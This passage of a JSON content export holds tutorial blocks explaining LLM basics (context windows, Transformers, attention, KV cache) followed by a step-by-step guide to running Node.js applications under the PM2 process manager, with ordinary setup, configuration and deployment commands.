    "after_description": "Note: cl100k_base is a particular tokenizer encoding. It is not necessarily the tokenizer used by every current LLM.",
    "createdAt": {
      "$date": "2026-12-12T15:34:50.514Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T15:34:59.502Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1d6a2508f3f569179dddac"
    },
    "type": "image",
    "asc_index": 9,
    "title": "What is a Context Window?",
    "value": "1797089828441-Screenshot-2026-12-12-at-22.06.44.png",
    "before_description": "This is one of the most important concepts for software architects.\n\nA context window is the maximum amount of token context a model can handle in a single request.\n\nImagine you are chatting with an AI assistant.\n\nConversation:\n1. You ask a question.\n2. AI answers.\n3. You ask another question.\n4. AI considers the relevant conversation history.\n5. AI generates another answer.\nThe model may receive the previous conversation as part of its context.",
    "after_description": "Why does this matter in software architecture?\nImagine you are building an AI customer support system.\n\nA customer uploads:\n- 20 PDF documents.\n- 5 years of transaction history.\n- 100 previous support conversations.\nYou cannot simply send everything to the LLM in every request.\n\nProblems include:\n- Context window limitations.\n- Increased API costs.\n- Higher response latency.\n- More irrelevant information.\n- Potentially worse answers.\n",
    "createdAt": {
      "$date": "2026-12-12T15:37:09.846Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T15:38:11.316Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1d6b0f08f3f569179dddad"
    },
    "type": "text",
    "asc_index": 10,
    "title": "What is Transformer Architecture?",
    "value": "Attention Is All You Need\nVaswani et al. (2017)\nhttps://proceedings.neurips.cc/paper_files/paper/2017/file/3f5ee243547dee91fbd053c1c4a845aa-Paper.pdf",
    "before_description": "Now we reach the most important technical concept.\n\nMost modern LLMs are based on the Transformer architecture, introduced in the 2017 research paper:",
    "after_description": "Before Transformers, many language models relied on recurrent neural networks (RNNs) and LSTMs to process sequences.\n\nTransformers introduced an attention-based architecture that can model relationships between tokens efficiently.",
    "createdAt": {
      "$date": "2026-12-12T15:41:03.444Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T15:41:58.808Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1d6bc208f3f569179dddae"
    },
    "type": "image",
    "asc_index": 11,
    "title": "4.1 Self-Attention",
    "value": "1797090228094-Screenshot-2026-12-12-at-22.13.11.png",
    "before_description": "Self-attention allows the model to determine which other tokens are relevant when processing a particular token.\nConsider:\nThe developer put the application on the server because it was ready.\nWhat does \"it\" refer to?\nThe model uses relationships between words and surrounding context to help interpret the sentence.\nFor example:",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-12T15:44:02.491Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T17:18:05.842Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1d820508f3f569179dddaf"
    },
    "type": "image",
    "asc_index": 12,
    "title": "4.2 Query, Key and Value (Q, K, V)",
    "value": "1797095898570-Screenshot-2026-12-12-at-23.47.30.png",
    "before_description": "This is a core Transformer concept.\n\nSelf-attention uses three important vectors:\nComponent\tPurpose\nQuery (Q)\tWhat information am I looking for?\nKey (K)\tWhat information do I contain?\nValue (V)\tWhat information can I provide?",
    "after_description": "Understand the concept:\n1. Query is compared against Keys.\n2. The model calculates attention scores.\n3. Softmax converts scores into weights.\n4. The weights determine how Values are combined.",
    "createdAt": {
      "$date": "2026-12-12T17:19:01.062Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T17:19:01.062Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1d826208f3f569179dddb0"
    },
    "type": "image",
    "asc_index": 13,
    "title": "4.3 Transformer architecture overview",
    "value": "1797096013138-gDu8YSZHy5kkKxpdmab_ybN_pkj0W5UVJQK9RJEPr-aPyVxK4ZRM48CY5BQC0l3ZG4UdHvVvNjlYRMMdr0C0i5cvkk-TTDyu6DCfkPhbzxI75MFCcFsCMwbXoINVXi59puFkk2ASbBAlfW0mkeNVJss76AKTIroJ3Bcp8DR4B6bOnUZK8PQnceS79zjSPdz9.jpeg",
    "before_description": "",
    "after_description": "A simplified decoder-only Transformer (used by many generative LLMs) works like this:\n1. Tokenisation: converts text into token IDs.\n2. Embedding: converts token IDs into numerical vectors.\n3. Positional information: represents token order.\n4. Self-attention: processes relationships between tokens.\n5. Feed-forward networks: further transform representations.\n6. Output layer: calculates probabilities for possible next tokens.\n7. Sampling/selection: selects the next token and repeats generation.\nOne important distinction: the Transformer is the neural network architecture; an LLM is a trained model built using an architecture and learned parameters.",
    "createdAt": {
      "$date": "2026-12-12T17:20:34.219Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T17:20:34.219Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1d82ef08f3f569179dddb1"
    },
    "type": "image",
    "asc_index": 14,
    "title": "5. How does an LLM generate a response?",
    "value": "1797096165031-Screenshot-2026-12-12-at-23.52.23.png",
    "before_description": "Let's put everything together.\n\nSuppose you send:\nExplain microservices architecture.\n\nThe model generates a response token by token.",
    "after_description": "This process is called autoregressive generation.\n\nThe model continues until it reaches a stopping condition, such as an end-of-response token or output limit.",
    "createdAt": {
      "$date": "2026-12-12T17:22:55.455Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T17:22:55.455Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1d83b408f3f569179dddb2"
    },
    "type": "text",
    "asc_index": 15,
    "title": "6. Important concepts for Software Architects",
    "value": "There are three additional concepts worth knowing.\n\nA. Temperature\n\nControls randomness in token selection.\nTemperature\tTypical behaviour\n0\tMore predictable output\n0.3\tRelatively consistent\n0.7\tMore varied\n1.0\tMore randomness\n\nThese are illustrative settings, not universal behavioural guarantees.\n\nB. KV Cache\n\nKV Cache stores previously calculated Key and Value representations during generation.\n\nWhy is this important?\n\nWithout caching, the model would repeatedly calculate attention information for previous tokens. KV caching can reduce repeated computation and improve generation speed.\n\nC. Attention complexity\n\nTraditional full self-attention has computational complexity that grows approximately quadratically with sequence length.\n\nFor a sequence of length (n):\n=====\nO(n^2)\n=====\n\nThis is one reason long context windows can be expensive.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-12T17:26:12.971Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T17:26:43.879Z"
    }
  },
  {
    "_id": {
      "$oid": "6b293d1f850c33a0b1ae03ce"
    },
    "type": "text",
    "asc_index": 0,
    "title": "1. What is PM2?",
    "value": "• Run applications in the background.\n• Restart applications after crashes.\n• Manage multiple applications from one command-line interface.\n• View application logs and monitor CPU and memory.\n• Run multiple instances in cluster mode.\n• Restore saved applications after a server reboot.",
    "before_description": "PM2 (Process Manager 2) is a process manager commonly used to keep Node.js applications running in\nproduction. It can start applications in the background, restart them after unexpected exits, collect logs, monitor\nresource usage, and manage multiple processes.\nTypical capabilities:",
    "after_description": "Without PM2: running node server.js directly gives you few process-management features. You must arrange\nrestart, monitoring, and startup behavior yourself.\nWith PM2: pm2 start server.js --name my-api registers and starts the application under PM2 management.",
    "createdAt": {
      "$date": "2026-12-21T14:52:15.457Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T14:52:17.557Z"
    },
    "created_at": {
      "$date": "2026-12-21T14:52:15.457Z"
    },
    "updated_at": {
      "$date": "2026-12-21T14:52:17.558Z"
    }
  },
  {
    "_id": {
      "$oid": "6b293d94850c33a0b1ae03cf"
    },
    "type": "text",
    "asc_index": 1,
    "title": "2. How PM2 works",
    "value": "Layer Responsibility\nYour application: Express, NestJS, Next.js, or another Node.js application.\nPM2 daemon: Starts, stops, restarts, monitors, and manages application processes.\nOperating system: Provides CPU, memory, networking, process scheduling, and services.",
    "before_description": "PM2 runs a background daemon that supervises application processes. You send commands to the daemon\nusing the PM2 CLI. The operating system still schedules and runs the Node.js processes.",
    "after_description": "PM2 is not a replacement for application design, a reverse proxy, a database, or a full container orchestrator.",
    "createdAt": {
      "$date": "2026-12-21T14:54:12.093Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T14:54:12.093Z"
    },
    "created_at": {
      "$date": "2026-12-21T14:54:12.093Z"
    }
  },
  {
    "_id": {
      "$oid": "6b293dec850c33a0b1ae03d0"
    },
    "type": "command",
    "asc_index": 2,
    "title": "3. Installation and first application",
    "value": "npm install pm2 -g\npm2 -v",
    "before_description": "Install PM2",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-21T14:55:40.881Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T14:55:40.881Z"
    },
    "created_at": {
      "$date": "2026-12-21T14:55:40.881Z"
    }
  },
  {
    "_id": {
      "$oid": "6b293dfd850c33a0b1ae03d1"
    },
    "type": "code",
    "asc_index": 3,
    "title": "",
    "value": "const express = require('express');\nconst app = express();\napp.get('/', (req, res) => {\n res.send('Hello from PM2!');\n});\napp.listen(3000, () => {\n console.log('Server running on port 3000');\n});",
    "before_description": "Create a simple Express server",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-21T14:55:57.451Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T14:55:57.451Z"
    },
    "created_at": {
      "$date": "2026-12-21T14:55:57.452Z"
    }
  },
  {
    "_id": {
      "$oid": "6b293e43850c33a0b1ae03d2"
    },
    "type": "command",
    "asc_index": 4,
    "title": "",
    "value": "pm2 start server.js --name my-api\npm2 list\npm2 show my-api",
    "before_description": "Start and inspect it",
    "after_description": "The --name option gives the process a readable name. Use that name in later commands.\n",
    "createdAt": {
      "$date": "2026-12-21T14:57:07.616Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T14:57:07.616Z"
    },
    "created_at": {
      "$date": "2026-12-21T14:57:07.616Z"
    }
  },
  {
    "_id": {
      "$oid": "6b293eb8850c33a0b1ae03d3"
    },
    "type": "command",
    "asc_index": 5,
    "title": "4. Essential process-management commands",
    "value": "#Start and register an application.\npm2 start server.js --name my-api \n\n#List managed processes and their states.\npm2 list\n\n#Show details about one process.\npm2 show my-api \n\n#Stop it but keep it registered.\npm2 stop my-api \n\n#Restart the process.\npm2 restart my-api \n\n#Request a graceful reload where supported, especially in cluster mode.\npm2 reload my-api \n\n#Stop and remove it from PM2's process list.\npm2 delete my-api \n\n#View logs for one application.\npm2 logs my-api \n\n#Open the interactive monitoring interface.\npm2 monit \n\n#Clear PM2-managed log files.\npm2 flush ",
    "before_description": "",
    "after_description": "Important distinction: stop preserves the process entry; delete removes it. A reload is not guaranteed to be\nzero-downtime for every app configuration.",
    "createdAt": {
      "$date": "2026-12-21T14:59:04.232Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:00:44.675Z"
    },
    "created_at": {
      "$date": "2026-12-21T14:59:04.232Z"
    },
    "updated_at": {
      "$date": "2026-12-21T15:00:44.675Z"
    }
  },
  {
    "_id": {
      "$oid": "6b293f5c850c33a0b1ae03d4"
    },
    "type": "command",
    "asc_index": 6,
    "title": "5. Logs and monitoring",
    "value": "pm2 logs\npm2 logs my-api\npm2 logs my-api --lines 100\npm2 monit\n",
    "before_description": "",
    "after_description": "By default, PM2 stores logs under ~/.pm2/logs/. Standard output and standard error are generally written to\nseparate files. Check the actual paths with pm2 show my-api.",
    "createdAt": {
      "$date": "2026-12-21T15:01:48.470Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:01:48.470Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:01:48.470Z"
    }
  },
  {
    "_id": {
      "$oid": "6b293fa7850c33a0b1ae03d5"
    },
    "type": "command",
    "asc_index": 7,
    "title": "",
    "value": "\npm2 install pm2-logrotate\n",
    "before_description": "Log rotation",
    "after_description": "Log rotation limits the growth of log files. Configure retention, maximum file size, and compression to match your\nserver's disk capacity and operational policy.",
    "createdAt": {
      "$date": "2026-12-21T15:03:03.066Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:03:03.066Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:03:03.066Z"
    }
  },
  {
    "_id": {
      "$oid": "6b293fd7850c33a0b1ae03d6"
    },
    "type": "code",
    "asc_index": 8,
    "title": "6. Ecosystem configuration",
    "value": "module.exports = {\n  apps: [\n    {\n      name: 'my-api',\n      script: './server.js',\n      instances: 1,\n      exec_mode: 'fork',\n      watch: false,\n      autorestart: true,\n      max_memory_restart: '500M',\n      env: {\n        NODE_ENV: 'development',\n        PORT: 3000\n      },\n      env_production: {\n        NODE_ENV: 'production',\n        PORT: 3000\n      }\n    }\n  ]\n};",
    "before_description": "An ecosystem file stores process definitions in version-controlled configuration rather than relying on long\ncommand lines.",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-21T15:03:51.883Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:03:51.883Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:03:51.883Z"
    }
  },
  {
    "_id": {
      "$oid": "6b293fe8850c33a0b1ae03d7"
    },
    "type": "command",
    "asc_index": 9,
    "title": "",
    "value": "pm2 start ecosystem.config.js\npm2 start ecosystem.config.js --env production\npm2 restart ecosystem.config.js --env production\n",
    "before_description": "",
    "after_description": "Use env_production with --env production. Keep secrets out of committed configuration files; inject\nthem through a secure deployment or secret-management system.",
    "createdAt": {
      "$date": "2026-12-21T15:04:08.970Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:04:08.970Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:04:08.970Z"
    }
  },
  {
    "_id": {
      "$oid": "6b294005850c33a0b1ae03d8"
    },
    "type": "command",
    "asc_index": 10,
    "title": "7. Cluster mode",
    "value": "pm2 start server.js -i 4\npm2 start server.js -i max\n",
    "before_description": "Cluster mode starts multiple Node.js worker processes and can distribute incoming connections between them.\nThis can help use multiple CPU cores for suitable network applications.",
    "after_description": "An ecosystem configuration can use instances: 4 and exec_mode: 'cluster'.\nDesign requirement: make the application stateless where possible. Do not rely on in-memory sessions or\nlocal process state being shared between workers. Use shared systems such as Redis or a database for\nsessions and persistent state.\nCluster mode is not a substitute for multi-server load balancing. It operates on processes managed on the same\nhost.",
    "createdAt": {
      "$date": "2026-12-21T15:04:37.420Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:04:37.420Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:04:37.420Z"
    }
  },
  {
    "_id": {
      "$oid": "6b294023850c33a0b1ae03d9"
    },
    "type": "code",
    "asc_index": 11,
    "title": "8. Reliability and advanced process settings",
    "value": "{\n name: 'my-api',\n script: './server.js',\n autorestart: true,\n restart_delay: 3000,\n min_uptime: '10s',\n max_restarts: 10\n}",
    "before_description": "Automatic restart and restart limits",
    "after_description": "Restart limits help prevent endless rapid restart loops. Investigate the underlying failure rather than treating\nrepeated restarts as a fix.",
    "createdAt": {
      "$date": "2026-12-21T15:05:07.645Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:05:07.645Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:05:07.645Z"
    }
  },
  {
    "_id": {
      "$oid": "6b294033850c33a0b1ae03da"
    },
    "type": "code",
    "asc_index": 12,
    "title": "",
    "value": "{\n name: 'my-api',\n script: './server.js',\n max_memory_restart: '500M'\n}\n",
    "before_description": "Memory restart threshold\n",
    "after_description": "PM2 can restart a process after its memory use exceeds the configured threshold. This is a safety mechanism,\nnot a cure for a memory leak. Monitor trends and diagnose memory growth.",
    "createdAt": {
      "$date": "2026-12-21T15:05:23.969Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:05:23.969Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:05:23.969Z"
    }
  },
  {
    "_id": {
      "$oid": "6b29404a850c33a0b1ae03db"
    },
    "type": "code",
    "asc_index": 13,
    "title": "",
    "value": "const server = app.listen(3000);\nfunction shutdown() {\n console.log('Shutting down gracefully');\n server.close(() => {\n // Close database pools and other resources here.\n process.exit(0);\n });\n setTimeout(() => process.exit(1), 10000).unref();\n}\nprocess.on('SIGINT', shutdown);\nprocess.on('SIGTERM', shutdown);",
    "before_description": "Graceful shutdown",
    "after_description": "A production shutdown handler should stop accepting new requests, allow in-flight requests to finish within a\nreasonable timeout, and close database connections, queues, and other resources. Ensure the timeout is\nappropriate for your application.",
    "createdAt": {
      "$date": "2026-12-21T15:05:46.629Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:05:46.629Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:05:46.629Z"
    }
  },
  {
    "_id": {
      "$oid": "6b294063850c33a0b1ae03dc"
    },
    "type": "command",
    "asc_index": 14,
    "title": "9. Start applications after server reboot",
    "value": "pm2 startup\n# Run the command PM2 prints for your operating system and user.\npm2 save\n",
    "before_description": "",
    "after_description": "The startup command configures a system service (commonly systemd on Linux). pm2 save stores the current\nprocess list for restoration. After changing the intended process list, save it again.\n\nTest reboot recovery on a non-critical server first. Ensure the service runs under the correct operating-system\nuser and has the correct working directory and environment",
    "createdAt": {
      "$date": "2026-12-21T15:06:11.986Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:06:11.986Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:06:11.986Z"
    }
  },
  {
    "_id": {
      "$oid": "6b294089850c33a0b1ae03dd"
    },
    "type": "command",
    "asc_index": 15,
    "title": "10. PM2 with Next.js and TypeScript",
    "value": "\nnpm ci\nnpm run build",
    "before_description": "Build the application before starting its production server.",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-21T15:06:49.968Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:06:49.968Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:06:49.969Z"
    }
  },
  {
    "_id": {
      "$oid": "6b2940a0850c33a0b1ae03de"
    },
    "type": "code",
    "asc_index": 16,
    "title": "",
    "value": "module.exports = {\n  apps: [\n    {\n      name: 'nextjs-frontend',\n      cwd: '/var/www/my-project',\n      script: 'node_modules/next/dist/bin/next',\n      args: 'start -p 3000',\n      instances: 1,\n      exec_mode: 'fork',\n      autorestart: true,\n      max_memory_restart: '1G',\n      env_production: {\n        NODE_ENV: 'production',\n        PORT: 3000\n      }\n    }\n  ]\n};",
    "before_description": "A simple Next.js production ecosystem example:",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-21T15:07:12.436Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:07:12.436Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:07:12.436Z"
    }
  },
  {
    "_id": {
      "$oid": "6b2940ac850c33a0b1ae03df"
    },
    "type": "command",
    "asc_index": 17,
    "title": "",
    "value": "pm2 start ecosystem.config.js --env production\npm2 list\npm2 logs nextjs-frontend\n",
    "before_description": "",
    "after_description": "This example assumes dependencies are installed in the project directory and the Next.js build output exists.\nAdapt the working directory, port, and runtime settings to your deployment",
    "createdAt": {
      "$date": "2026-12-21T15:07:24.802Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:07:24.802Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:07:24.802Z"
    }
  },
  {
    "_id": {
      "$oid": "6b2940df850c33a0b1ae03e0"
    },
    "type": "command",
    "asc_index": 18,
    "title": "11. PM2 with Jenkins CI/CD",
    "value": "\nnpm ci\nnpm test\nnpm run build\npm2 startOrReload ecosystem.config.js --env production\npm2 save",
    "before_description": "A typical pipeline is: checkout source, install dependencies, run tests, build, deploy a release, reload PM2, and\nverify application health.",
    "after_description": "Deployment safeguards:\n• Use a dedicated deployment account with only the permissions it needs.\n• Inject secrets securely; do not print them in build logs.\n• Build and validate before switching production traffic.\n• Use release directories and a controlled current symlink for rollback.\n• Run an HTTP health check after reload and fail the pipeline if it fails.\n• Keep a known-good release available for recovery.\nNote: startOrReload is convenient, but it does not by itself implement an atomic deployment or guarantee\nzero downtime. Design the release switch, readiness checks, and rollback process separately.",
    "createdAt": {
      "$date": "2026-12-21T15:08:15.843Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:08:15.843Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:08:15.844Z"
    }
  },
  {
    "_id": {
      "$oid": "6b294119850c33a0b1ae03e1"
    },
    "type": "code",
    "asc_index": 19,
    "title": "12. Production architecture",
    "value": "Nginx => TLS termination, reverse proxy, routing, and possibly load balancing.\nPM2 => Supervision and management of Node.js processes on a host.\nNode.js => app Business logic and HTTP/API handling.\nRedis => Shared cache, queues, or session storage where appropriate.\nDatabase => Persistent application data.\nJenkins => Build, test, and deployment automation.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-21T15:09:13.010Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:09:13.010Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:09:13.010Z"
    }
  },
  {
    "_id": {
      "$oid": "6b294144850c33a0b1ae03e2"
    },
    "type": "code",
    "asc_index": 20,
    "title": "",
    "value": "PM2 => Node.js process management.\nDocker => Packaging applications and dependencies into containers.\nKubernetes => Container orchestration across a cluster of machines.\nNginx => HTTP reverse proxy and traffic management.\nJenkins => CI/CD automation.",
    "before_description": "PM2, Docker, and Kubernetes solve different problems:",
    "after_description": "When Kubernetes already manages container health and restarts, PM2 is often unnecessary inside the\ncontainer. Avoid adding layers without a clear operational reason.",
    "createdAt": {
      "$date": "2026-12-21T15:09:56.224Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:09:56.224Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:09:56.224Z"
    }
  },
  {
    "_id": {
      "$oid": "6b294178850c33a0b1ae03e3"
    },
    "type": "command",
    "asc_index": 21,
    "title": "Quick command reference",
    "value": "# Install\nnpm install pm2 -g\n# Start and inspect\npm2 start server.js --name my-api\npm2 list\npm2 show my-api\n# Manage\npm2 stop my-api\npm2 restart my-api\npm2 reload my-api\npm2 delete my-api\n# Logs and monitoring\npm2 logs my-api\npm2 logs my-api --lines 100\npm2 monit\n# Configuration and startup\npm2 start ecosystem.config.js --env production\npm2 startup\npm2 save\n# Deployment\npm2 startOrReload ecosystem.config.js --env production",
    "before_description": "",
    "after_description": "Happy Coding! ;)",
    "createdAt": {
      "$date": "2026-12-21T15:10:48.531Z"
    },
    "updatedAt": {
      "$date": "2026-12-21T15:10:48.531Z"
    },
    "created_at": {
      "$date": "2026-12-21T15:10:48.531Z"
    }
  }
];
